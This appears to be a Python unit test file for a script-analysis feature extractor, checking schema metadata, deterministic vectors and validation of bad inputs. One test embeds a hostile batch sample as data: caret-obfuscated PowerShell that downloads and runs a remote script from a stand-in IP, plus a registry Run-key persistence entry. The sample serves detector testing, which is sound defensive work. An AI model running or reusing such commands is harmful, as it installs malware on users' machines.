"""Unit tests for versioned Feature Extraction schema & determinism."""

import pytest

from app.features import (
    FEATURE_DIMENSION,
    FEATURE_NAMES,
    FEATURE_SCHEMA_VERSION,
    extract_feature_vector,
    extract_features_dict,
    get_feature_schema_hash,
    get_feature_schema_metadata,
    validate_feature_vector,
)


def test_feature_schema_metadata_and_dimension() -> None:
    meta = get_feature_schema_metadata()
    assert meta["schema_version"] == FEATURE_SCHEMA_VERSION
    assert meta["dimension"] == FEATURE_DIMENSION == len(FEATURE_NAMES)
    assert len(meta["groups"]) == 8
    assert len(get_feature_schema_hash()) == 64


def test_extract_feature_vector_is_deterministic_and_valid() -> None:
    script = """@echo off
p^o^w^e^r^s^h^e^l^l -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.12/a.ps1')"
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Test /d "%TEMP%\\a.exe" /f
"""
    v1 = extract_feature_vector(script)
    v2 = extract_feature_vector(script)
    assert v1 == v2
    assert len(v1) == FEATURE_DIMENSION
    validate_feature_vector(v1)

    d = extract_features_dict(script)
    assert d["obf_detected"] == 1.0
    assert d["url_count"] >= 1.0
    assert d["ip_count"] >= 1.0
    assert d["cat_persistence_findings"] >= 1.0


def test_validate_feature_vector_rejects_wrong_dimension_and_nan() -> None:
    with pytest.raises(ValueError, match="dimension mismatch"):
        validate_feature_vector([0.0] * (FEATURE_DIMENSION - 1))

    bad = [0.0] * FEATURE_DIMENSION
    bad[3] = float("nan")
    with pytest.raises(ValueError, match="non-finite"):
        validate_feature_vector(bad)
